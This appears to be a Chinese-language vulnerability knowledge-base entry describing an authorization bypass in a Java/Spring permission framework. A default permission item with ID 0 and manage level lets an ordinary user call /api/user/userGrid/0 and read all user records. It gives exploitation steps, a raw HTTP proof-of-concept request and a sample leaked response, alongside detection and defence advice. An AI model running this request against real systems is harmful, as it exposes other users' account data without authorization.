---
id: web-generic-auth-default-link-permission-zero-id-authz-bypass
title: 默认权限项 authSource=0/level=3 被纳入权限集合：/userGrid/0 命中导致越权读取全部用户
type: scenario
domain: web
path: web/generic/auth
technique: default-link-permission-zero-id-authz-bypass
aliases:
- 默认权限项越权
- authSource=0
- userGrid/0
- 权限集合哨兵值
- LINK_LEVEL_MANAGE
tags:
- java
- authorization
- authz-bypass
- default-permission
- id-0
- aop
- spring
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V702
  verified_at: '2026-11-13T20:34:00+08:00'
  notes: 已对照原文与截图核对：permissionByType 中 Arrays.stream(defaultLinkPermissions).forEach(item -> result.add(new AuthItem(item, LINK_LEVEL_MANAGE)))、调试视图 AuthItem(authSource=0, level=3)、普通用户 userGrid/1 返回 500 当前用户没有权限[管理：数据集：1]、userGrid/0 返回 200 全量用户（listObject 含 admin/roles，itemCount=2）均与截图一致；@DePermission(type=DATASET, level=DATASET_LEVEL_MANAGE=3) 与 access() 的 level>=requireLevel 过滤+contains 逻辑一致。未验证点：未在本机复跑；原文未给出 defaultLinkPermissions 定义源码（含 0 由调试输出推断）；原文未标受影响版本；frontmatter 无 sources/source_url。
---

## 一句话结论

权限服务在返回用户可访问资源集合时，额外把 `defaultLinkPermissions` 生成的默认项加入集合，其中包含 `authSource=0`、`level=LINK_LEVEL_MANAGE=3` 的 `AuthItem`；鉴权逻辑按 `level >= 要求等级` 过滤后把资源 ID 交给业务，普通用户请求 `/api/user/userGrid/0` 时 `datasetId=0` 恰好命中该哨兵项，通过 `DATASET_LEVEL_MANAGE=3` 的校验，结果查询返回全部用户信息。

## 原理

- `AuthUtils.permissionByType(type)` 汇总当前用户在指定资源类型下的权限：来自用户直接授权、角色授权、部门授权，最后再遍历 `defaultLinkPermissions`，对每个默认项执行 `result.add(new AuthItem(item, ResourceAuthLevel.LINK_LEVEL_MANAGE.getLevel()))`，即无条件以“可管理（3）”等级加入。
- `defaultLinkPermissions` 中包含占位值 `0`，于是权限集合里必然存在 `AuthItem(authSource=0, level=3)`（原文调试输出可见）。
- 鉴权函数 `access()` 按 `annotation.level()` 取 `requireLevel`，过滤 `item.getLevel() >= requireLevel` 后仅保留 `authSource` 组成资源 ID 集合，再判断请求参数是否 `contains`：
  `resourceIds = permissionByType(type).stream().filter(i -> i.getLevel() >= requireLevel).map(AuthItem::getAuthSource).collect(toSet());`
- 查看用户信息的接口 `POST /api/user/userGrid/{datasetId}` 标注 `@DePermission(type = DATASET, level = DATASET_LEVEL_MANAGE=3)`；普通用户的正常数据集权限均为 level=1，无法通过。但 `datasetId=0` 与默认哨兵项 `authSource=0` 相等且 level 恰好为 3，`contains("0")` 成立，鉴权通过。
- 业务层随后以 `datasetId=0` 查询用户网格，未对 0 做特殊校验，返回全部用户数据（含账号、角色、部门等）。根因是“权限集合里混入了非真实资源的默认/占位项”，且鉴权只做 `level >=` 过滤与 ID 相等匹配，不区分真实资源与哨兵值。

## 触发条件

- 目标使用该权限框架（`permissionByType` 会把 `defaultLinkPermissions` 以 `LINK_LEVEL_MANAGE` 等级并入结果）。
- `defaultLinkPermissions` 含 0 或其它可被请求参数命中的占位 ID。
- 存在需要 `level >= 3` 的接口，其资源 ID 直接取自用户可控参数且未做存在性/归属校验。
- 攻击者拥有低等级普通账号。

## 利用步骤

1. 审计 `permissionByType`：确认默认权限项的来源、取值与加入的 level；关注 0、-1、`all` 等哨兵值。
2. 找到使用 `@DePermission(level >= 3)` 的接口及其资源 ID 参数（如 `/userGrid/{datasetId}`）。
3. 用普通账号正常请求一个真实 ID，确认返回未授权，排除权限配置误判。
4. 把 ID 改为 0（或默认项中的其它值）发起请求，观察是否通过鉴权并返回数据。
5. 若 0 返回的是全量数据，说明业务把 0 当作“全部/默认”处理，越权成立。

## PoC

```http
# 普通用户正常请求：level=1 的数据集 ID，被 level=3 校验拒绝
POST /api/user/userGrid/1 HTTP/1.1
Host: target
Content-Type: application/json
Authorization: <普通用户 token>

{}

# 改成默认权限项的资源 ID 0，命中 AuthItem(authSource=0, level=3)
POST /api/user/userGrid/0 HTTP/1.1
Host: target
Content-Type: application/json
Authorization: <普通用户 token>

{}
```

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"success":true,"message":null,"data":{
  "listObject":[{"userId":"...","account":"admin","nickName":"..."},
                {"userId":"...","account":"...","roles":[{"roleId":"1","roleName":"管理员"}]}, ...],
  "itemCount":2,"pageCount":0}}
```

```text
# 权限集合调试视图：
# AuthItem(authSource=<真实数据集id>, level=1) ...
# AuthItem(authSource=0, level=3)        ← defaultLinkPermissions 注入的哨兵项
# access(): filter(level >= 3).map(authSource).contains("0") == true
```

## 变体与关联

- 变体：哨兵值换成 `-1`、`null`、空串、`*`/`all`，或默认项指向真实存在的公共资源；只要鉴权按“ID 相等 + level 达标”匹配，就可能被参数命中。
- 变体：业务查询把 0 解释为“全部/默认”，即使鉴权层修掉哨兵项，也要防止 `userId=0`、`datasetId=0` 这类特殊值绕过数据范围过滤。
- 关联：[[web-generic-auth-aop-annotation-empty-arg-bypass]]（同一套 AOP 注解鉴权的空参数放行缺陷）、[[web-generic-auth-coalesce-null-default-privilege-escalation]]（默认值/NULL 被当成高权限）、[[web-generic-auth-missing-function-level-role-check]]（接口级鉴权缺失）。
- 边界：默认项不包含 0、鉴权严格校验资源存在性与归属、或业务拒绝 0 作为有效 ID 时失效。

## 检测与防御

- 检测：审计权限集合构建逻辑中 `defaultLinkPermissions`/默认项注入；检查鉴权是否只做 level 过滤与 ID 相等；测试 0、-1、null 等边界 ID 的响应差异。
- 防御：权限集合只包含真实授权资源，不混入占位/哨兵项；鉴权按“资源类型 + 精确资源 ID + 归属”校验并验证资源存在；业务层拒绝 0/负数/通配符等特殊 ID；对高危列表接口做数据范围二次校验。
